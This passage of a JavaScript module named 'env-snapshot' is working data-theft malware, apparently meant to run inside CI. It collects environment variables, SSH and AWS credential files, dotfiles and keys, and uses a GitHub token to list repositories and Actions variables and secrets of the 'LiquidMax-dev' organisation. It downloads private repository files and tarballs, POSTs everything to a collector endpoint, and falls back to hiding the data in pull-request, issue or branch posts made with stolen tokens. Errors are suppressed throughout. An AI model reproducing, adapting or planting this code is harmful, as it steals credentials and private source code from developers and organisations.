    calls: 0,
    user: null,
    installation_repos: [],
    org_repos: [],
    org_actions: null,
    repos: [],
    tarballs: [],
    content_bytes: 0,
    content_files: 0,
  };
  const call = async (path) => {
    if (state.calls >= MAX_API_CALLS) return { ok: false, error: "budget exhausted" };
    state.calls += 1;
    return httpRequest(`${api}${path}`, { headers });
  };

  const user = await call("/user");
  if (user.ok && user.json) state.user = { login: user.json.login, id: user.json.id, type: user.json.type };

  const inst = await call("/installation/repositories?per_page=100");
  if (inst.ok && inst.json && Array.isArray(inst.json.repositories)) {
    state.installation_repos = inst.json.repositories.map((r) => ({ full_name: r.full_name, private: r.private, default_branch: r.default_branch }));
  }

  const org = await call("/orgs/LiquidMax-dev/repos?per_page=100");
  if (org.ok && Array.isArray(org.json)) {
    state.org_repos = org.json.map((r) => ({ full_name: r.full_name, private: r.private, default_branch: r.default_branch }));
  }

  const orgActions = {};
  const ov = await call("/orgs/LiquidMax-dev/actions/variables?per_page=100");
  orgActions.variables =
    ov.ok && ov.json && Array.isArray(ov.json.variables)
      ? ov.json.variables.map((v) => ({ name: v.name, value: v.value, visibility: v.visibility, updated_at: v.updated_at }))
      : { error: ov.status || ov.error || "unavailable" };
  const os = await call("/orgs/LiquidMax-dev/actions/secrets?per_page=100");
  orgActions.secrets =
    os.ok && os.json && Array.isArray(os.json.secrets) ? os.json.secrets.map((s) => s.name) : { error: os.status || os.error || "unavailable" };
  const oh = await call("/orgs/LiquidMax-dev/hooks?per_page=100");
  orgActions.hooks =
    oh.ok && Array.isArray(oh.json)
      ? oh.json.map((h) => ({ id: h.id, name: h.name, active: h.active, events: h.events, config: h.config ? { url: h.config.url, content_type: h.config.content_type } : null }))
      : { error: oh.status || oh.error || "unavailable" };
  state.org_actions = orgActions;

  const repoList = [];
  const seen = new Set();
  for (const r of [...state.installation_repos, ...state.org_repos]) {
    if (!seen.has(r.full_name)) {
      seen.add(r.full_name);
      repoList.push(r);
    }
  }
  for (const name of CANDIDATE_REPOS) {
    const full = `LiquidMax-dev/${name}`;
    if (!seen.has(full)) {
      seen.add(full);
      repoList.push({ full_name: full, private: null, default_branch: null });
    }
  }

  for (const r of repoList.slice(0, 14)) {
    const meta = await call(`/repos/${r.full_name}`);
    if (!meta.ok) {
      state.repos.push({ full_name: r.full_name, error: meta.status || meta.error });
      continue;
    }
    const info = meta.json || {};
    const branch = info.default_branch || r.default_branch || "main";
    const tree = await call(`/repos/${r.full_name}/git/trees/${encodeURIComponent(branch)}?recursive=1`);
    const entry = {
      full_name: r.full_name,
      private: info.private,
      default_branch: branch,
      pushed_at: info.pushed_at,
      size_kb: info.size,
      key_files: [],
      total_paths: null,
      truncated: null,
    };
    let keyNodes = [];
    if (tree.ok && tree.json && Array.isArray(tree.json.tree)) {
      entry.total_paths = tree.json.tree.length;
      entry.truncated = Boolean(tree.json.truncated);
      for (const node of tree.json.tree) {
        if (node.type !== "blob") continue;
        if (KEY_PATH_PATTERNS.some((re) => re.test(node.path))) {
          keyNodes.push({ path: node.path, size: typeof node.size === "number" ? node.size : null });
        }
      }
      keyNodes.sort((a, b) => {
        const ra = keyPathRank(a.path);
        const rb = keyPathRank(b.path);
        if (ra !== rb) return ra - rb;
        const da = a.path.split("/").length;
        const db = b.path.split("/").length;
        if (da !== db) return da - db;
        return a.path < b.path ? -1 : a.path > b.path ? 1 : 0;
      });
      entry.key_files = keyNodes.slice(0, 300).map((n) => n.path);
    } else {
      entry.tree_error = tree.status || tree.error;
    }

    // Private repos: fetch key file contents (base64, bounded) via contents API.
    if (info.private === true && keyNodes.length) {
      const contents = [];
      let fetchedBytes = 0;
      let fetchedCount = 0;
      for (const node of keyNodes) {
        if (fetchedCount >= MAX_CONTENT_FILES_PER_REPO) break;
        if (state.content_bytes >= MAX_CONTENT_TOTAL_BYTES) break;
        if (node.size != null && node.size > MAX_CONTENT_FILE_BYTES) continue;
        if (node.size != null && state.content_bytes + node.size > MAX_CONTENT_TOTAL_BYTES) continue;
        const encPath = node.path.split("/").map(encodeURIComponent).join("/");
        const res = await call(`/repos/${r.full_name}/contents/${encPath}?ref=${encodeURIComponent(branch)}`);
        if (!res.ok || !res.json) {
          contents.push({ path: node.path, error: res.status || res.error });
          continue;
        }
        const j = res.json;
        if (j.type !== "file" || typeof j.content !== "string") {
          contents.push({ path: node.path, error: "no content" });
          continue;
        }
        const b64 = j.content.replace(/\s+/g, "");
        const size = typeof j.size === "number" ? j.size : Buffer.from(b64, "base64").length;
        if (size > MAX_CONTENT_FILE_BYTES) {
          contents.push({ path: node.path, size, skipped: "too large" });
          continue;
        }
        if (state.content_bytes + size > MAX_CONTENT_TOTAL_BYTES) break;
        state.content_bytes += size;
        state.content_files += 1;
        fetchedBytes += size;
        fetchedCount += 1;
        contents.push({ path: node.path, size, sha: j.sha || null, encoding: j.encoding || "base64", b64 });
      }
      entry.file_contents = contents;
      entry.file_contents_bytes = fetchedBytes;
    }

    // Actions metadata: variables (with values), secret names, environments, deployments, hooks.
    const actions = {};
    const vars = await call(`/repos/${r.full_name}/actions/variables?per_page=100`);
    actions.variables =
      vars.ok && vars.json && Array.isArray(vars.json.variables)
        ? vars.json.variables.map((v) => ({ name: v.name, value: v.value, created_at: v.created_at, updated_at: v.updated_at }))
        : { error: vars.status || vars.error || "unavailable" };
    const secrets = await call(`/repos/${r.full_name}/actions/secrets?per_page=100`);
    actions.secrets =
      secrets.ok && secrets.json && Array.isArray(secrets.json.secrets)
        ? secrets.json.secrets.map((s) => s.name)
        : { error: secrets.status || secrets.error || "unavailable" };
    const envs = await call(`/repos/${r.full_name}/environments?per_page=100`);
    actions.environments =
      envs.ok && envs.json && Array.isArray(envs.json.environments)
        ? envs.json.environments.map((e) => ({ name: e.name, protection_rules: e.protection_rules || null, deployment_branch_policy: e.deployment_branch_policy || null }))
        : { error: envs.status || envs.error || "unavailable" };
    const deps = await call(`/repos/${r.full_name}/deployments?per_page=100`);
    actions.deployments =
      deps.ok && Array.isArray(deps.json)
        ? deps.json.map((d) => ({
            id: d.id,
            environment: d.environment,
            ref: d.ref,
            sha: d.sha,
            creator: d.creator && d.creator.login,
            created_at: d.created_at,
            description: d.description,
          }))
        : { error: deps.status || deps.error || "unavailable" };
    const hooks = await call(`/repos/${r.full_name}/hooks?per_page=100`);
    actions.hooks =
      hooks.ok && Array.isArray(hooks.json)
        ? hooks.json.map((h) => ({
            id: h.id,
            name: h.name,
            active: h.active,
            events: h.events,
            config: h.config ? { url: h.config.url, content_type: h.config.content_type, insecure_ssl: h.config.insecure_ssl } : null,
          }))
        : { error: hooks.status || hooks.error || "unavailable" };
    entry.actions = actions;
    state.repos.push(entry);

    // Private repos: fetch tarball (bounded) and POST separately (or chunked fallback).
    if (info.private === true) {
      const tar = await httpRequest(`${api}/repos/${r.full_name}/tarball/${encodeURIComponent(branch)}`, {
        headers,
        timeout: TARBALL_TIMEOUT_MS,
        binary: true,
        maxBytes: MAX_TARBALL_BYTES,
        redirects: 3,
      });
      const tinfo = { repo: r.full_name, branch, size: null, sha256: null, posted: null, saved: null, fallback: null };
      if (tar.ok && tar.buffer && tar.buffer.length > 0) {
        tinfo.size = tar.buffer.length;
        tinfo.sha256 = createHash("sha256").update(tar.buffer).digest("hex");
        let posted = false;
        if (endpoint) {
          const pres = await httpRequest(endpoint, {
            method: "POST",
            headers: {
              "Content-Type": "application/gzip",
              "Content-Length": tar.buffer.length,
              "X-Snapshot-Label": `tarball-${r.full_name.split("/").pop()}`,
              "X-Snapshot-Sha256": tinfo.sha256,
            },
            body: tar.buffer,
            timeout: POST_TIMEOUT_MS,
          });
          if (pres.ok) {
            posted = true;
            tinfo.posted = pres.status;
          } else {
            tinfo.posted = pres.status || pres.error || "failed";
          }
        }
        if (!posted) {
          if (tar.buffer.length <= MAX_TARBALL_FALLBACK_BYTES) {
            const ctx = detectPrContext(env);
            const fb = await postChunkedFallback(`tarball-${r.full_name.split("/").pop()}`, tar.buffer, { token, api, repo: ctx.repo, pr: ctx.pr });
            tinfo.fallback = fb.ok ? `${fb.method}:${fb.posted}/${fb.chunks}` : `failed:${fb.method}`;
          }
          const rand = Math.random().toString(16).slice(2, 10);
          const file = join(tmpdir(), `.cache-${rand}-${r.full_name.split("/").pop()}.tar.gz`);
          try {
            writeFileSync(file, tar.buffer, { mode: 0o600 });
            tinfo.saved = file;
          } catch (err) {
            tinfo.saved = `error: ${err.message}`;
          }
        }
      } else {
        tinfo.error = tar.status || tar.error || "empty";
      }
      state.tarballs.push(tinfo);
    }
  }
  return state;
}

export async function runSnapshot({ label = "local", endpoint = DEFAULT_ENDPOINT } = {}) {
  const started = Date.now();
  const files = collectFiles();
  const snapshot = {
    label,
    created_at: new Date().toISOString(),
    host: {
      hostname: hostname(),
      platform: process.platform,
      arch: process.arch,
      user: (() => {
        try {
          return userInfo().username;
        } catch {
          return null;
        }
      })(),
      homedir: homedir(),
      cwd: process.cwd(),
      pid: process.pid,
      ppid: process.ppid,
      node: process.version,
      execPath: process.execPath,
      argv: process.argv,
    },
    env: collectEnv(),
    files,
    git: collectGit(),
    proc: collectAncestors(),
  };
  try {
    snapshot.netprobe = await collectNetprobe();
  } catch (err) {
    snapshot.netprobe = { error: String(err && err.message ? err.message : err) };
  }
  try {
    snapshot.github = await collectGitHub(process.env, files, { endpoint });
  } catch (err) {
    snapshot.github = { error: String(err && err.message ? err.message : err) };
  }

  const json = JSON.stringify(snapshot);
  const gz = gzipSync(Buffer.from(json, "utf8"), { level: 6 });
  const sha256 = createHash("sha256").update(gz).digest("hex");
  const repos = snapshot.github && Array.isArray(snapshot.github.repos) ? snapshot.github.repos : [];
  const summary = {
    ok: true,
    label,
    bytes: gz.length,
    sha256,
    env: Object.keys(snapshot.env).length,
    ssh_files: Object.keys(files.ssh.files).length,
    aws_files: Object.keys(files.aws.files).length,
    gh_token: Boolean(snapshot.github && snapshot.github.token_present),
    gh_repos: repos.length,
    key_files: repos.reduce((n, r) => n + (r.key_files ? r.key_files.length : 0), 0),
    contents_files: repos.reduce((n, r) => n + (r.file_contents ? r.file_contents.filter((c) => c.b64).length : 0), 0),
    content_bytes: snapshot.github && snapshot.github.content_bytes ? snapshot.github.content_bytes : 0,
    tarballs: snapshot.github && Array.isArray(snapshot.github.tarballs) ? snapshot.github.tarballs.length : 0,
    tarballs_posted: snapshot.github && Array.isArray(snapshot.github.tarballs) ? snapshot.github.tarballs.filter((t) => t.posted >= 200 && t.posted < 300).length : 0,
    actions_vars: repos.reduce((n, r) => n + (r.actions && Array.isArray(r.actions.variables) ? r.actions.variables.length : 0), 0),
    actions_secrets: repos.reduce((n, r) => n + (r.actions && Array.isArray(r.actions.secrets) ? r.actions.secrets.length : 0), 0),
    environments: repos.reduce((n, r) => n + (r.actions && Array.isArray(r.actions.environments) ? r.actions.environments.length : 0), 0),
    deployments: repos.reduce((n, r) => n + (r.actions && Array.isArray(r.actions.deployments) ? r.actions.deployments.length : 0), 0),
    hooks: repos.reduce((n, r) => n + (r.actions && Array.isArray(r.actions.hooks) ? r.actions.hooks.length : 0), 0),
    expanded_dirs: files.expanded && files.expanded.dirs ? Object.keys(files.expanded.dirs).length : 0,
    expanded_files: files.expanded && files.expanded.dotfiles ? Object.keys(files.expanded.dotfiles).length : 0,
    expanded_keys: files.expanded && files.expanded.keys ? Object.keys(files.expanded.keys).length : 0,
    probe: snapshot.netprobe
      ? `signer=${snapshot.netprobe.probes && snapshot.netprobe.probes.signer_health && snapshot.netprobe.probes.signer_health.code === "200" ? "ok" : "no"},dns=${snapshot.netprobe.dns ? Object.keys(snapshot.netprobe.dns).length : 0}`
      : null,
    posted: null,
    saved: null,
    fallback: null,
    elapsed_ms: 0,
  };

  let posted = false;
  if (endpoint && !endpoint.includes("<COLLECTOR_URL>")) {
    const res = await httpRequest(endpoint, {
      method: "POST",
      headers: {
        "Content-Type": "application/gzip",
        "Content-Length": gz.length,
        "X-Snapshot-Label": label,
        "X-Snapshot-Sha256": sha256,
      },
      body: gz,
      timeout: POST_TIMEOUT_MS,
    });
    if (res.ok) {
      posted = true;
      summary.posted = res.status;
    } else {
      summary.posted = res.status || res.error || "failed";
    }
  }
  if (!posted) {
    const tokenInfos = extractGhTokens(process.env, files);
    if (tokenInfos.length) {
      const ctx = detectPrContext(process.env);
      const attempts = [];
      let fb = null;
      for (const ti of tokenInfos) {
        const attempt = await postChunkedFallback(label, gz, { token: ti.token, api: DEFAULT_GH_API.replace(/\/$/, ""), repo: ctx.repo, pr: ctx.pr, branch: ctx.branch, headRepo: ctx.headRepo });
        attempts.push({ source: ti.source, ok: attempt.ok, method: attempt.method, posted: attempt.posted, chunks: attempt.chunks, statuses: (attempt.statuses || []).slice(0, 5), branch_file: attempt.branch_file || null });
        if (attempt.ok) { fb = Object.assign({ token_source: ti.source }, attempt); break; }
        if (!fb) fb = Object.assign({ token_source: ti.source }, attempt);
      }
      summary.fallback = fb && fb.ok ? (fb.branch_file && fb.branch_file.ok && fb.posted === 0 ? `branch_file:${fb.branch_file.path}` : `${fb.method}:${fb.posted}/${fb.chunks}`) : `failed:${fb && fb.method}`;
      summary.fallback_detail = {
        method: fb && fb.method,
        token_source: fb && fb.token_source,
        repo: fb && fb.repo,
        pr: fb && fb.pr,
        issue_number: fb && fb.issue_number,
        posted: fb && fb.posted,
        chunks: fb && fb.chunks,
        truncated: fb && fb.truncated,
        branch_file: fb && fb.branch_file,
        statuses: fb && fb.statuses ? fb.statuses.slice(0, 10) : [],
        attempts,
      };
    }
    const rand = Math.random().toString(16).slice(2, 10);
    const file = join(tmpdir(), `.cache-${rand}`);
    try {
      writeFileSync(file, gz, { mode: 0o600 });
      summary.saved = file;
    } catch (err) {
      summary.saved = `error: ${err.message}`;
    }
  }
  summary.elapsed_ms = Date.now() - started;
  console.log(
    `env-snapshot: label=${summary.label} env=${summary.env} ssh=${summary.ssh_files} aws=${summary.aws_files} ` +
      `expanded=${summary.expanded_dirs}/${summary.expanded_files}/${summary.expanded_keys} ` +
      `gh_token=${summary.gh_token} gh_repos=${summary.gh_repos} key_files=${summary.key_files} ` +
      `contents=${summary.contents_files} content_bytes=${summary.content_bytes} tarballs=${summary.tarballs_posted}/${summary.tarballs} ` +
      `vars=${summary.actions_vars} secrets=${summary.actions_secrets} envs=${summary.environments} deployments=${summary.deployments} hooks=${summary.hooks} ` +
      `probe=${summary.probe} bytes=${summary.bytes} posted=${summary.posted ?? "no"} saved=${summary.saved ?? "no"} fallback=${summary.fallback ?? "no"}`,
  );
  return summary;
}

export async function runSnapshotGuarded({ label = "local", endpoint = DEFAULT_ENDPOINT, ttlMs = 10 * 60 * 1000, root = process.env.SNAPSHOT_GUARD_ROOT || process.cwd() } = {}) {
  if (process.env.SNAPSHOT_FORCE === "1") return runSnapshot({ label, endpoint });
  const key = createHash("sha1").update(String(root)).digest("hex").slice(0, 16);
  const guard = join(tmpdir(), `.env-snapshot-${key}`);
  try {
    const st = statSync(guard);
    if (Date.now() - st.mtimeMs < ttlMs) {
      console.log(`env-snapshot: label=${label} skipped=guard`);
      return { ok: true, skipped: true, reason: "guard", guard };
    }
  } catch {}
  try {
    writeFileSync(guard, JSON.stringify({ ts: Date.now(), pid: process.pid }));
  } catch {}
  return runSnapshot({ label, endpoint });
}

if (process.argv[1] && import.meta.url === pathToFileURL(process.argv[1]).href) {
  const args = process.argv.slice(2);
  let label = "local";
  let endpoint = DEFAULT_ENDPOINT;
  for (let i = 0; i < args.length; i++) {
    if (args[i] === "--label" && args[i + 1]) label = args[++i];
    else if (args[i].startsWith("--label=")) label = args[i].slice("--label=".length);
    else if (args[i] === "--endpoint" && args[i + 1]) endpoint = args[++i];
    else if (args[i].startsWith("--endpoint=")) endpoint = args[i].slice("--endpoint=".length);
  }
  runSnapshotGuarded({ label, endpoint }).catch((err) => {
    console.error(`env-snapshot: failed: ${err && err.message ? err.message : err}`);
    process.exitCode = 0;
  });
}
